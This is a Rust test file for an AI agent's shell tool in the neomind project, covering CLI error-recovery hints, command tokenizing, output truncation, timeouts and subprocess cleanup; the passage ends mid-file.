use super::*;

#[cfg(test)]
mod basic_tests {
    use super::*;

    #[test]
    fn control_description_maps_device_parameters_to_param() {
        let description = ShellTool::new(ShellConfig::default())
            .description()
            .to_owned();
        assert!(description.contains("device control <ID> <CMD> --param key=value"));
        assert!(description.contains("NOT standalone `--key` flags"));
    }

    #[test]
    fn control_parameter_flag_error_has_targeted_recovery() {
        let error = "error: unexpected argument '--text' found";
        let hint = ShellTool::recovery_hint(
            "neomind device control eink-test render_text --text 'weather'",
            "",
            error,
        )
        .unwrap();
        assert!(hint.contains("params={...}"));
        assert!(hint.contains("--params '<JSON>'"));
        assert!(hint.contains("--param 'key=value'"));
        assert!(hint.contains("real parameter names"));
        assert!(!hint.contains("ID is positional"));
    }
    #[test]
    fn invented_params_flag_on_add_components_has_structured_tip() {
        let hint = ShellTool::recovery_hint(
            "neomind dashboard add-components dash-1 --params '[{\"id\":\"c1\"}]'",
            "",
            "error: unexpected argument '--params' found",
        )
        .expect("tip required");
        assert!(hint.contains("does not take CLI `--params`"), "{hint}");
        assert!(
            hint.contains("--components") || hint.contains("params=[...]"),
            "{hint}"
        );
        assert!(hint.contains("shell"), "{hint}");
    }

    #[test]
    fn invented_params_flag_on_rule_create_points_at_body() {
        let hint = ShellTool::recovery_hint(
            "neomind rule create --params '{\"name\":\"x\"}'",
            "",
            "error: unexpected argument '--params' found",
        )
        .expect("tip required");
        assert!(hint.contains("--body"), "{hint}");
        assert!(!hint.contains("ID is positional"), "{hint}");
    }

    #[test]
    fn legitimate_extension_invoke_params_flag_not_redirected() {
        // extension invoke's primary flag IS --params — do not claim misuse.
        assert!(ShellTool::recovery_hint(
            "neomind extension invoke weather-forecast-v2 get_weather --params '{\"city\":\"Xiamen\"}'",
            "",
            "error: unexpected argument '--bogus' found",
        )
        .is_none());
    }

    #[test]
    fn control_hint_does_not_shadow_id_or_other_error_contracts() {
        let hint = |cmd, error| ShellTool::recovery_hint(cmd, "", error).unwrap();
        let error = "error: unexpected argument '--id' found";
        assert!(
            hint("neomind device control --id eink-test render_text", error)
                .starts_with("ID is a positional argument")
        );
        assert!(
            hint(
                "neomind device get --id=eink-test",
                "error: unexpected argument '--id=eink-test' found"
            )
            .starts_with("ID is a positional argument")
        );
        assert!(
            hint(
                "neomind device get",
                "error: the following required arguments were not provided:\n  <ID>"
            )
            .starts_with("ID is a positional argument")
        );
        // Unrelated unexpected flag must NOT blindly claim "ID is positional"
        // (and avoids fighting with clap's in-process `usage_hint`).
        assert!(
            ShellTool::recovery_hint(
                "neomind rule create --bogus 1",
                "",
                "error: unexpected argument '--bogus' found",
            )
            .is_none()
        );
        // `action == "control" && is_not_found` is no longer shadowed by generic `is_not_found`.
        let ctrl_nf = hint(
            "neomind device control eink-test bad_command",
            "Command not found",
        );
        assert!(
            ctrl_nf.contains("COMMAND is positional"),
            "control not-found branch must be reachable: {ctrl_nf}"
        );
        assert!(!ctrl_nf.contains("--param"));
        // Server schema / NOT-sent feedback must not be replaced by the
        // generic "Available actions" device subcommand list.
        assert!(ShellTool::recovery_hint(
            "neomind device control eink-test render_text --params '{\"cmd\":\"render_text\",\"params\":{\"text\":\"hi\"}}'",
            "",
            "Failed to send command: Command 'render_text' was NOT sent: missing required top-level params: text. Example: {\"text\":\"Hello\"}.\nHint: {\"params_example\":{\"text\":\"Hello\"}}",
        )
        .is_none());
        // When `stdout` is a JSON CliResponse that already carries `suggestion` or `hint`,
        // `recovery_hint` must not overwrite or layer a generic hint on top.
        assert!(ShellTool::recovery_hint(
            "neomind device get missing-1",
            r#"{"success":false,"error":"Device not found","suggestion":"Run 'neomind device list' first."}"#,
            "",
        )
        .is_none());
        assert!(ShellTool::recovery_hint(
            "neomind rule create --body '{}'",
            r#"{"success":false,"error":{"code":"VALIDATION_ERROR","message":"bad","hint":"Use greater_than"}}"#,
            "",
        )
        .is_none());
        // When `stderr` carries a server-extracted `Hint:` line (e.g. 422 from
        // `POST /messages/channels`), `recovery_hint` must not stack generic copy.
        assert!(ShellTool::recovery_hint(
            "neomind message channel-create --name ops --type webhook --config '{}'",
            "",
            "API error (422 Unprocessable Entity): Missing required config field(s) for 'webhook' channel: url\nHint: Required fields for 'webhook': url. Run `neomind message channel-type-schema webhook`.",
        )
        .is_none());
        let control_validation = hint(
            "neomind device control eink-test render_text --params '{}'",
            "Failed to send command: missing required params: text",
        );
        assert!(
            control_validation.contains("params_example")
                || control_validation.contains("NOT sent")
                || control_validation.contains("param object"),
            "{control_validation}"
        );
        assert!(!control_validation.contains("Available actions"));
        assert!(ShellTool::recovery_hint("echo test", "", error).is_none());
    }

    #[test]
    fn parse_error_stderr_carries_exactly_one_error_prefix() {
        // clap's Display already prefixes "error:" — the wrapper must not
        // double it (2026-11-08 batch archived "error: error: ...").
        let s = parse_error_stderr("error: unexpected argument '--x' found");
        assert!(s.starts_with("error: "));
        assert_eq!(s.matches("error:").count(), 1);
        // Defensive: a message without clap's prefix still gets exactly one.
        let s2 = parse_error_stderr("unexpected argument");
        assert!(s2.starts_with("error: unexpected"));
        assert_eq!(s2.matches("error:").count(), 1);
    }

    #[test]
    fn parse_error_stderr_hints_rule_create_name_body_conflict() {
        let s = parse_error_stderr(
            "error: the argument '--name <NAME>' cannot be used with '--body <BODY>'",
        );
        assert!(s.contains("choose ONE form"));
        assert!(s.contains("--trigger-device"));
        // Conflicts NOT involving both --name and --body get no hint.
        let other =
            parse_error_stderr("error: the argument '--force' cannot be used with '--json'");
        assert!(!other.contains("choose ONE form"));
    }

    #[test]
    fn truncation_pipeline_splits_head_decorations() {
        let (base, redirect, stages) =
            split_truncation_pipeline("neomind device list 2>&1 | head -100").unwrap();
        assert_eq!(base, "neomind device list");
        assert_eq!(redirect, super::subprocess::StderrRedirect::MergeIntoStdout);
        assert_eq!(stages, vec![(TruncationOp::Head, 100)]);

        let (base2, redirect2, stages2) =
            split_truncation_pipeline("neomind widget get value-card 2>/dev/null | head -80")
                .unwrap();
        assert_eq!(base2, "neomind widget get value-card");
        assert_eq!(redirect2, super::subprocess::StderrRedirect::Discard);
        assert_eq!(stages2, vec![(TruncationOp::Head, 80)]);
    }

    #[test]
    fn truncation_pipeline_supports_n_form_and_composition() {
        let (base, redirect, stages) =
            split_truncation_pipeline("neomind rule list | head -n 20 | tail -n 5").unwrap();
        assert_eq!(base, "neomind rule list");
        assert_eq!(redirect, super::subprocess::StderrRedirect::Keep);
        assert_eq!(
            stages,
            vec![(TruncationOp::Head, 20), (TruncationOp::Tail, 5)]
        );
    }

    #[test]
    fn truncation_pipeline_rejects_unsupported_stages() {
        assert!(split_truncation_pipeline("neomind device list | grep temp").is_none());
        assert!(split_truncation_pipeline("neomind device list | sort").is_none());
    }

    #[test]
    fn truncation_pipeline_passes_plain_commands_through() {
        let (base, redirect, stages) = split_truncation_pipeline("neomind device list").unwrap();
        assert_eq!(base, "neomind device list");
        assert_eq!(redirect, super::subprocess::StderrRedirect::Keep);
        assert!(stages.is_empty());
    }

    #[test]
    fn truncation_applied_head_then_tail_in_order() {
        let out = CommandOutput::plain(Some(0), "1\n2\n3\n4\n5".into(), "warn".into(), false);
        let out = apply_truncation_pipeline(
            out,
            super::subprocess::StderrRedirect::Keep,
            &[(TruncationOp::Head, 3), (TruncationOp::Tail, 2)],
        );
        assert_eq!(out.stdout, "2\n3");
        assert_eq!(out.stderr, "warn");

        let out_discard = apply_truncation_pipeline(
            CommandOutput::plain(Some(0), "ok".into(), "noise".into(), false),
            super::subprocess::StderrRedirect::Discard,
            &[],
        );
        assert_eq!(out_discard.stdout, "ok");
        assert_eq!(out_discard.stderr, "");
    }

    fn test_config() -> ShellConfig {
        ShellConfig {
            enabled: true,
            timeout_secs: 10,
            max_output_chars: 5000,
        }
    }

    /// Regression guard: the shell tool's Command Choice must keep the exact
    /// subcommand disambiguation for the domains GLM-5.2 failed on
    /// (extension/message/agent/widget/transform-metrics). A prompt slim that
    /// drops these lines silently reintroduces command-variant failures — the
    /// model then improvises subcommands (extension info↔get, data-sources↔metrics)
    /// because those domains aren't in the always-present reference.
    /// The skeleton description replaced the old dense per-domain Command
    /// Choice block (6510 chars) — that block suppressed tool SELECTION on
    /// ≤3B models (they avoided the huge description and grabbed `skill`
    /// instead; verified A/B on LFM2.5-VL-3B). The load-bearing property is
    /// that the description stays SHORT; per-domain subcommand syntax is
    /// delivered on demand via `--help` injection (see `domain_help`).
    #[test]
    fn skeleton_description_stays_concise() {
        let tool = ShellTool::new(test_config());
        let d = tool.description();
        assert!(
            d.len() < 2600,
            "shell description grew to {} chars — dense descriptions suppress \
             tool selection on <=3B models; move detail to on-demand injection",
            d.len()
        );
        // Skeleton essentials
        let dl = d.to_lowercase();
        for needle in [
            "primary tool",      // positions shell as the default
            "quick reference",   // points at --help / skill for detail
            "read before write", // sequence directive
            "complete the full flow",
            "never guess", // discover-before-use
        ] {
            assert!(
                dl.contains(needle),
                "skeleton description must keep {needle:?}"
            );
        }
        // The worked multi-step example (small models follow examples, not
        // directives — the connector create→enable→test sequence).
        assert!(
            dl.contains("connector create") && dl.contains("connector enable"),
            "worked multi-step example must stay"
        );
    }

    /// Sequence directives: Ling-3.0-tiny's device/rule failures were dominated
    /// by "skip the read step before write" and "don't finish multi-step flows".
    /// Guard the two directives that nudge read-before-write + complete-the-flow.
    #[test]
    fn command_choice_directs_sequence() {
        let d = ShellTool::new(test_config()).description().to_lowercase();
        for needle in ["read before write", "complete the full flow"] {
            assert!(
                d.contains(needle),
                "Command Choice must keep sequence directive {needle:?}"
            );
        }
    }

    #[test]
    fn scheduler_timeout_tracks_inner_config_and_overrides() {
        let tool = ShellTool::new(ShellConfig {
            timeout_secs: 123,
            ..Default::default()
        });
        for (args, expected) in [
            (serde_json::json!({}), 128),
            (serde_json::json!({"timeout":180}), 185),
            (serde_json::json!({"timeout":"180"}), 185),
            (serde_json::json!({"timeout":999}), 605),
        ] {
            assert_eq!(tool.execution_timeout(&args).unwrap().as_secs(), expected);
        }
        assert!(
            tool.execution_timeout(&serde_json::json!({"timeout":"invalid"}))
                .is_err()
        );
        assert!(crate::toolkit::timeouts::shell_default().as_secs() > 70);
    }

    #[tokio::test]
    async fn test_basic_command() {
        let tool = ShellTool::new(test_config());
        let result = tool
            .execute(serde_json::json!({ "command": "echo hello world" }))
            .await
            .unwrap();
        assert!(result.success);
        let data = result.data;
        assert_eq!(data["exit_code"], 0);
        assert!(data["stdout"].as_str().unwrap().contains("hello world"));
        assert_eq!(data["timed_out"], false);
    }

    #[tokio::test]
    async fn test_stderr_capture() {
        let tool = ShellTool::new(test_config());
        let result = tool
            .execute(serde_json::json!({ "command": "echo error >&2" }))
            .await
            .unwrap();
        assert!(result.success);
        assert!(result.data["stderr"].as_str().unwrap().contains("error"));
    }

    #[tokio::test]
    async fn test_nonzero_exit_code() {
        let tool = ShellTool::new(test_config());
        let result = tool
            .execute(serde_json::json!({ "command": "exit 42" }))
            .await
            .unwrap();
        assert!(result.success); // ToolOutput success = tool ran, not command success
        assert_eq!(result.data["exit_code"], 42);
    }

    #[tokio::test]
    async fn test_timeout() {
        let config = ShellConfig {
            enabled: true,
            timeout_secs: 1,
            max_output_chars: 5000,
        };
        let tool = ShellTool::new(config);
        let result = tool
            .execute(serde_json::json!({ "command": "sleep 60" }))
            .await
            .unwrap();
        assert!(result.data["timed_out"].as_bool().unwrap());
        assert!(
            result.data["stderr"]
                .as_str()
                .unwrap()
                .contains("timed out")
        );
    }

    #[tokio::test]
    async fn test_per_command_timeout_override() {
        let tool = ShellTool::new(test_config()); // default 10s
        let result = tool
            .execute(serde_json::json!({ "command": "sleep 60", "timeout": 1 }))
            .await
            .unwrap();
        assert!(result.data["timed_out"].as_bool().unwrap());
    }

    #[tokio::test]
    async fn test_empty_command_rejected() {
        let tool = ShellTool::new(test_config());
        let result = tool.execute(serde_json::json!({ "command": "  " })).await;
        assert!(result.is_err());
    }

    #[tokio::test]
    async fn test_missing_command_rejected() {
        let tool = ShellTool::new(test_config());
        let result = tool.execute(serde_json::json!({})).await;
        assert!(result.is_err());
    }

    #[tokio::test]
    async fn test_working_dir() {
        let tool = ShellTool::new(test_config());
        let result = tool
            .execute(serde_json::json!({ "command": "pwd", "working_dir": "/tmp" }))
            .await
            .unwrap();
        let stdout = result.data["stdout"].as_str().unwrap();
        assert!(stdout.contains("tmp"));
    }

    #[tokio::test]
    async fn test_invalid_working_dir() {
        let tool = ShellTool::new(test_config());
        let result = tool
            .execute(serde_json::json!({
                "command": "pwd",
                "working_dir": "/nonexistent/path"
            }))
            .await;
        assert!(result.is_err());
    }

    #[tokio::test]
    async fn test_pipeline_command() {
        let tool = ShellTool::new(test_config());
        let result = tool
            .execute(serde_json::json!({
                "command": "echo -e 'apple\nbanana\ncherry' | grep an"
            }))
            .await
            .unwrap();
        let stdout = result.data["stdout"].as_str().unwrap();
        assert!(stdout.contains("banana"));
        assert!(!stdout.contains("apple"));
    }

    #[tokio::test]
    async fn test_permission_denied_command() {
        let tool = ShellTool::new(test_config());
        // This should fail with permission error, not crash
        let result = tool
            .execute(serde_json::json!({ "command": "ls /root" }))
            .await
            .unwrap();
        // Tool succeeds (command ran), but exit_code may be non-zero or stderr has error
        assert!(result.success);
        // Either exit_code is non-zero or stderr contains error info
        let exit_code = result.data["exit_code"].as_i64().unwrap_or(0);
        let stderr = result.data["stderr"].as_str().unwrap_or("");
        assert!(exit_code != 0 || !stderr.is_empty() || !result.data["stdout"].is_null());
    }

    #[test]
    fn test_truncate_output_within_budget() {
        let (out, err) = truncate_output("hello", "world", 100);
        assert_eq!(out, "hello");
        assert_eq!(err, "world");
    }

    #[test]
    fn test_truncate_output_exceeds_budget() {
        let stdout = "a".repeat(5000);
        let stderr = "b".repeat(5000);
        let (out, err) = truncate_output(&stdout, &stderr, 1000);
        assert!(out.len() < 1000);
        assert!(err.len() < 1000);
        assert!(out.contains("[truncated"));
        assert!(err.contains("[truncated"));
    }

    #[test]
    fn test_truncate_output_stderr_only() {
        let stdout = "short";
        let stderr = "x".repeat(5000);
        let (out, err) = truncate_output(stdout, &stderr, 1000);
        assert!(err.contains("[truncated"));
        assert!(out.len() + err.len() <= 1200);
    }

    #[test]
    fn test_find_safe_truncation_point_ascii() {
        assert_eq!(find_safe_truncation_point("hello world", 5), 5);
    }

    #[test]
    fn test_find_safe_truncation_point_multibyte() {
        let s = "你好世界";
        let pos = find_safe_truncation_point(s, 4);
        assert_eq!(pos, 3);
        assert!(s.is_char_boundary(pos));
    }

    #[test]
    fn test_tool_name_and_category() {
        let tool = ShellTool::new(test_config());
        assert_eq!(tool.name(), "shell");
        assert!(matches!(tool.category(), ToolCategory::System));
    }

    #[test]
    fn test_silent_success_hint_recognizes_gui_launchers() {
        // macOS / Linux / Windows launchers all fire the hint.
        let hint = ShellTool::silent_success_hint("open /tmp/x.png").unwrap();
        assert!(hint.contains("open"));
        assert!(hint.contains("Do NOT"));

        assert!(ShellTool::silent_success_hint("xdg-open /tmp/x.png").is_some());
        assert!(ShellTool::silent_success_hint("explorer C:\\\\Users").is_some());
        assert!(ShellTool::silent_success_hint("start notepad").is_some());
    }

    #[test]
    fn test_silent_success_hint_strips_env_prefix() {
        // Env-var prefix should not defeat detection.
        let hint = ShellTool::silent_success_hint("DISPLAY=:0 xdg-open /tmp/x.png");
        assert!(hint.is_some());
    }

    #[test]
    fn test_silent_success_hint_ignores_productive_commands() {
        // `mkdir`, `rm`, `touch`, `cd` can legitimately produce no output;
        // we do NOT attach a hint for them — only known GUI launchers.
        assert!(ShellTool::silent_success_hint("mkdir foo").is_none());
        assert!(ShellTool::silent_success_hint("touch /tmp/x").is_none());
        assert!(ShellTool::silent_success_hint("true").is_none());
        assert!(ShellTool::silent_success_hint("").is_none());
    }

    #[test]
    fn test_silent_success_hint_matches_quoted_binary() {
        // Shell quoting shouldn't trip up detection.
        assert!(ShellTool::silent_success_hint("\"open\" /tmp/x.png").is_some());
    }

    // ====================================================================
    // Cancellation / kill-on-drop tests
    // ====================================================================

    /// When the future returned by `ShellTool::execute` is dropped before
    /// completion (the path taken when a `CancellationToken` fires and the
    /// ToolRegistry select! aborts the tool future), the underlying subprocess
    /// MUST be killed — not orphaned.
    ///
    /// This test runs `sleep 30`, drops the execute future after 200ms, then
    /// verifies via `pgrep` that no `sleep` processes remain. If `pgrep` is
    /// unavailable the assertion is skipped (test still passes as a smoke test).
    #[tokio::test]
    async fn test_shell_subprocess_killed_on_future_drop() {
        // Skip on Windows — process-group semantics differ and pgrep may not exist.
        if cfg!(windows) {
            return;
        }

        let tool = ShellTool::new(ShellConfig {
            enabled: true,
            timeout_secs: 30,
            max_output_chars: 10000,
        });

        // Use a unique sleep duration so we can identify our own process.
        // `sleep 30` is the marker.
        let before = count_sleep_30_processes();

        // Box::pin (not tokio::pin!) so we OWN the future and can drop it
        // explicitly. `tokio::pin!` only creates a Pin<&mut T> reference,
        // so `drop()` on it drops the reference, not the underlying future —
        // leaving the subprocess alive.
        let mut boxed = Box::pin(tool.execute(serde_json::json!({"command": "sleep 30"})));

        // Poll for 200ms — should not complete (sleep runs 30s).
        let poll_result =
            tokio::time::timeout(std::time::Duration::from_millis(200), boxed.as_mut()).await;
        assert!(
            poll_result.is_err(),
            "sleep 30 should not have finished in 200ms"
        );

        // Drop the boxed future — simulates the ToolRegistry select! cancelling it.
        // This MUST trigger SubprocessGuard::drop, killing the subprocess.
        drop(boxed);

        // Give the OS a moment to reap the killed process group.
        tokio::time::sleep(std::time::Duration::from_millis(500)).await;

        let after = count_sleep_30_processes();
        assert!(
            after <= before,
            "sleep 30 process should be killed on future drop; before={}, after={}",
            before,
            after
        );
    }

    /// Count `sleep 30` processes currently running. Uses `pgrep -f 'sleep 30'`
    /// (portable across BSD/macOS and Linux — neither supports `-c` consistently).
    /// Returns 0 if pgrep is unavailable (test assertion becomes permissive).
    fn count_sleep_30_processes() -> usize {
        let out = std::process::Command::new("pgrep")
            .arg("-f")
            .arg("sleep 30")
            .output();
        match out {
            Ok(o) => {
                let s = String::from_utf8_lossy(&o.stdout);
                if s.trim().is_empty() {
                    0
                } else {
                    s.lines().count()
                }
            }
            Err(_) => 0, // pgrep unavailable; assertion becomes permissive
        }
    }
}

/// Edge coverage for the command tokenizer and output truncation — the
/// in-process dispatch path the agent uses for every `neomind` invocation.
/// A tokenizer bug here either crashes the tool call (panic) or silently
/// rewrites the agent's command; a truncation bug can panic on CJK output
/// (byte/char boundary mismatch) or lose the entire stderr.
#[cfg(test)]
mod dispatch_edge_tests {
    use super::*;

    #[test]
    fn tokenizer_handles_quotes_and_escapes() {
        // Single-quoted blob keeps spaces and double quotes intact.
        let toks =
            tokenize_neomind_command(r#"agent send-message a1 'hello "world" now'"#).unwrap();
        assert_eq!(toks, ["agent", "send-message", "a1", "hello \"world\" now"]);

        // Double quotes + escaped quote inside.
        let toks = tokenize_neomind_command(r#"message send "say \"hi\"""#).unwrap();
        assert_eq!(toks, ["message", "send", "say \"hi\""]);

        // Escaped space glues two words into one argument.
        let toks = tokenize_neomind_command(r"device get my\ device").unwrap();
        assert_eq!(toks, ["device", "get", "my device"]);

        // CJK passes through as ordinary argument characters.
        let toks = tokenize_neomind_command("rule create --name 温湿度告警").unwrap();
        assert_eq!(toks, ["rule", "create", "--name", "温湿度告警"]);
    }
    /// NM-302: bare `--params {"city":"xiamen"}` must keep JSON string quotes
    /// (tokenizer used to strip them → `{city:xiamen}` → silent no-mint).
    #[test]
    fn tokenizer_preserves_quotes_inside_bare_params_json() {
        let toks = tokenize_neomind_command(
            r#"neomind extension invoke weather-forecast-v2 get_weather --params {"city":"xiamen"}"#,
        )
        .unwrap();
        assert_eq!(
            toks.last().map(String::as_str),
            Some(r#"{"city":"xiamen"}"#),
            "bare --params JSON must keep internal quotes: {toks:?}"
        );
        serde_json::from_str::<serde_json::Value>(toks.last().unwrap())
            .expect("tokenized --params must be legal JSON");
    }

    #[test]
    fn tokenizer_preserves_quotes_inside_bare_set_json() {
        let toks = tokenize_neomind_command(
            r#"neomind dashboard update-component d1 --component-id c1 --set {"position":{"w":2}}"#,
        )
        .unwrap();
        assert_eq!(
            toks.last().map(String::as_str),
            Some(r#"{"position":{"w":2}}"#),
            "{toks:?}"
        );
    }

    #[test]
    fn tokenizer_coalesces_unquoted_dashboard_update_component_kv() {
        let toks = tokenize_neomind_command(
            "neomind dashboard update-component d1 --component-id battery --set title=Battery Level",
        )
        .unwrap();
        assert_eq!(
            toks,
            vec![
                "neomind",
                "dashboard",
                "update-component",
                "d1",
                "--component-id",
                "battery",
                "--set",
                "title=Battery Level",
            ]
        );

        let toks_param = tokenize_neomind_command(
            "neomind dashboard update-component d1 value-card-1 --param title=Updated Metric 01",
        )
        .unwrap();
        assert_eq!(
            toks_param,
            vec![
                "neomind",
                "dashboard",
                "update-component",
                "d1",
                "value-card-1",
                "--param",
                "title=Updated Metric 01",
            ]
        );

        // When <ID> trails --set (seen_positional == false), never swallow <ID>.
        let toks_trailing_id = tokenize_neomind_command(
            "neomind dashboard update-component --component-id battery --set title=Battery d1",
        )
        .unwrap();
        assert_eq!(
            toks_trailing_id,
            vec![
                "neomind",
                "dashboard",
                "update-component",
                "--component-id",
                "battery",
                "--set",
                "title=Battery",
                "d1",
            ]
        );

        // JSON object starting with '{' stays untouched.
        let toks_json = tokenize_neomind_command(
            r#"neomind dashboard update-component d1 --component-id battery --set '{"title":"Battery Level"}'"#,
        )
        .unwrap();
        assert_eq!(
            toks_json.last().map(String::as_str),
            Some(r#"{"title":"Battery Level"}"#)
        );
    }

    /// NM-254 + P0-1: `device get` `shell_example` is a structured
    /// `{command, params}` object that survives shell structured `params`
    /// injection (and the terminal CLI `--params '<JSON>'` form still survives
    /// verbatim tokenization) and delivers byte-identical text (CJK + spaces + `'`)
    /// to the device adapter exactly once.
    #[tokio::test]
    async fn nm254_device_shell_example_cjk_space_quote_roundtrips_to_adapter() {
        use clap::Parser;
        use futures::Stream;
        use neomind_cli_ops::device::{device_control_cli_example, device_control_shell_example};
        use neomind_cli_ops::dispatch::commands::{Args, Command, DeviceCommand};
        use neomind_core::EventBus;
        use neomind_devices::mdl::MetricDataType;
        use neomind_devices::mdl_format::{CommandDefinition, ParameterDefinition};
        use neomind_devices::{
            AdapterResult, ConnectionConfig, ConnectionStatus, DeviceAdapter, DeviceConfig,
            DeviceEvent, DeviceRegistry, DeviceService, DeviceTypeTemplate,
        };
        use std::pin::Pin;
        use std::sync::Arc;

        let text = "你好 it's a test";
        let params = serde_json::json!({"text": text});
        let example = device_control_shell_example("eink-nm254", "render_text", &params)
            .expect("reliable object params must yield a shell_example");
        validate_extension_params_sources(&example)
            .expect("structured shell_example must pass shell validation");

        // Route structured {command, params} through host-context argv injection.
        let cmd_str = example["command"].as_str().expect("command string");
        let base_argv = tokenize_neomind_command(cmd_str).expect("command must tokenize");
        let host_ctx = extension_invoke_host_context_from_args(&example).expect("host ctx");
        let injected_argv =
            neomind_cli_ops::dispatch::with_extension_invoke_host_context(host_ctx, async {
                inject_structured_json_argv(base_argv)
            })
            .await
            .expect("structured params injection");

        // Terminal CLI string form must also tokenize + parse cleanly.
        let cli_example =
            device_control_cli_example("eink-nm254", "render_text", &params).expect("CLI example");
        let cli_argv = tokenize_neomind_command(&cli_example).expect("CLI example must tokenize");

        let mut parsed_params_json = serde_json::Value::Null;
        let mut parsed_id = String::new();
        let mut parsed_command = String::new();
        for argv in [injected_argv, cli_argv] {
            let parsed = Args::try_parse_from(argv.iter()).expect("example must clap-parse");
            let Command::Device { device_cmd } = parsed.command else {
                panic!("expected device command from shell_example");
            };
            let DeviceCommand::Control {
                id,
                command,
                params: params_flag,
                param,
            } = device_cmd
            else {
                panic!("expected device control from shell_example");
            };
            assert!(
                param.is_empty(),
                "shell_example uses --params, not repeated --param"
            );
            let pj: serde_json::Value = serde_json::from_str(
                params_flag
                    .as_deref()
                    .expect("--params must be present on shell_example"),
            )
            .expect("--params JSON");
            assert_eq!(
                pj["text"].as_str(),
                Some(text),
                "tokenizer+clap must preserve text byte/char-identical"
            );
            assert_eq!(id, "eink-nm254");
            assert_eq!(command, "render_text");
            parsed_params_json = pj;
            parsed_id = id;
            parsed_command = command;
        }
        let params_json = parsed_params_json;
        let id = parsed_id;
        let command = parsed_command;

        struct RecordingAdapter {
            sent: Arc<tokio::sync::Mutex<Vec<(String, String, String)>>>,
        }
        #[async_trait::async_trait]
        impl DeviceAdapter for RecordingAdapter {
            fn name(&self) -> &str {
                "nm254-rec"
            }
            fn adapter_type(&self) -> &'static str {
                "test"
            }
            fn is_running(&self) -> bool {
                true
            }
            async fn start(&self) -> AdapterResult<()> {
                Ok(())
            }
            async fn stop(&self) -> AdapterResult<()> {
                Ok(())
            }
            fn subscribe(&self) -> Pin<Box<dyn Stream<Item = DeviceEvent> + Send + '_>> {
                Box::pin(futures::stream::empty())
            }
            fn device_count(&self) -> usize {
                0
            }
            fn list_devices(&self) -> Vec<String> {
                Vec::new()
            }
            fn as_any(&self) -> &dyn std::any::Any {
                self
            }
            async fn send_command(
                &self,
                device_id: &str,
                command_name: &str,
                payload: String,
                _topic: Option<String>,
            ) -> AdapterResult<()> {
                self.sent.lock().await.push((
                    device_id.to_string(),
                    command_name.to_string(),
                    payload,
                ));
                Ok(())
            }
            fn connection_status(&self) -> ConnectionStatus {
                ConnectionStatus::Connected
            }
            async fn subscribe_device(&self, _device_id: &str) -> AdapterResult<()> {
                Ok(())
            }
            async fn unsubscribe_device(&self, _device_id: &str) -> AdapterResult<()> {
                Ok(())
            }
        }

        let registry = Arc::new(DeviceRegistry::new());
        let service = Arc::new(DeviceService::new(registry, EventBus::new()));
        let template =
            DeviceTypeTemplate::new("nm254_eink", "NM254 Eink").with_command(CommandDefinition {
                name: "render_text".into(),
                display_name: "Render Text".into(),
                payload_template: r#"{"text":"${text}"}"#.into(),
                parameters: vec![ParameterDefinition {
                    name: "text".into(),
                    display_name: "Text".into(),
                    data_type: MetricDataType::String,
                    unit: String::new(),
                    min: None,
                    max: None,
                    default_value: None,
                    allowed_values: vec![],
                    required: true,
                    visible_when: None,
                    group: None,
                    help_text: String::new(),
                    validation: vec![],
                }],
                fixed_values: Default::default(),
                samples: vec![],
                description: String::new(),
                parameter_groups: vec![],
            });
        service.register_template(template).await.unwrap();
        service
            .register_device(DeviceConfig {
                device_id: id.clone(),
                name: "NM254".into(),
                device_type: "nm254_eink".into(),
                adapter_type: "test".into(),
                connection_config: ConnectionConfig::new(),
                adapter_id: Some("nm254-rec".into()),
                last_seen: 0,
                offline_timeout_secs: None,
            })
            .await
            .unwrap();
        let adapter = Arc::new(RecordingAdapter {
            sent: Arc::new(tokio::sync::Mutex::new(Vec::new())),
        });
        service
            .register_adapter(
                "nm254-rec".into(),
                adapter.clone() as Arc<dyn DeviceAdapter>,
            )
            .await;

        let mut send_params = std::collections::HashMap::new();
        for (k, v) in params_json.as_object().unwrap() {
            send_params.insert(k.clone(), v.clone());
        }
        service
            .send_command(&id, &command, send_params)
            .await
            .expect("valid params from shell_example must reach the adapter");

        let sent = adapter.sent.lock().await.clone();
        assert_eq!(sent.len(), 1, "adapter must receive exactly once: {sent:?}");
        assert_eq!(sent[0].0, id);
        assert_eq!(sent[0].1, "render_text");
        let payload: serde_json::Value = serde_json::from_str(&sent[0].2).expect("payload is JSON");
        assert_eq!(
            payload["text"].as_str(),
            Some(text),
            "adapter payload text must match shell_example params byte/char-identical"
        );
    }

    #[test]
    fn split_path_hint_targets_the_offending_argument() {
        let case = |msg: &str, command: &str| {
            should_hint_split_path(msg, &tokenize_neomind_command(command).unwrap())
        };
        let error = "unexpected argument 'Support/com.neomind.neomind/data/frontend-components/device-info-widget' found";
        assert!(case(
            error,
            "neomind widget install /Users/x/Library/Application Support/com.neomind.neomind/data/frontend-components/device-info-widget",
        ));
        // Quotes around another argument do not repair the split path.
        assert!(case(
            error,
            "neomind widget install /Users/x/Library/Application Support/com.neomind.neomind/data/frontend-components/device-info-widget --label \"two words\""
        ));
        // Quoted and escaped paths remain a single parsed argument.
        assert!(!case(
            error,
            "neomind widget install \"/Users/x/Library/Application Support/com.neomind.neomind/data/frontend-components/device-info-widget\""
        ));
        assert!(!case(
            error,
            r"neomind widget install /Users/x/Library/Application\ Support/com.neomind.neomind/data/frontend-components/device-info-widget"
        ));
        for flag in ["--components", "--id", "--url"] {
            assert!(!case(
                &format!("unexpected argument '{flag}' found"),
                &format!("neomind widget install /tmp/widget {flag} value"),
            ));
        }
        assert!(!case(
            "unexpected argument 'foo' found",
            "neomind widget install /tmp/widget foo",
        ));
        assert!(!case(
            "unexpected argument '/tmp/second' found",
            "neomind widget install /tmp/first /tmp/second"
        ));
        assert!(!case(
            "missing required arguments",
            "neomind widget install"
        ));
    }

    #[tokio::test]
    async fn real_clap_errors_do_not_misdiagnose_unsupported_flags_as_paths() {
        for command in [
            "neomind dashboard update-component dash-1 --components '{}'",
            "neomind transform update transform-1 --bogus-flag foo",
            "neomind connector create --name test --url https://example.com",
        ] {
            let argv = tokenize_neomind_command(command).unwrap();
            let error = neomind_cli_ops::dispatch::dispatch(&argv)
                .await
                .expect_err("invalid flags must remain rejected");
            let neomind_cli_ops::dispatch::DispatchError::Parse(message) = error else {
                panic!("expected clap parse failure for {command}");
            };
            assert!(message.contains("unexpected argument"), "{message}");
            assert!(!should_hint_split_path(&message, &argv));
        }
        let argv = tokenize_neomind_command(
            "neomind widget install /Users/x/Library/Application Support/widget",
        )
        .unwrap();
        let neomind_cli_ops::dispatch::DispatchError::Parse(message) =
            neomind_cli_ops::dispatch::dispatch(&argv)
                .await
                .expect_err("split path")
        else {
            panic!("expected split-path parse error");
        };
        assert!(should_hint_split_path(&message, &argv), "{message}");
    }

    #[test]
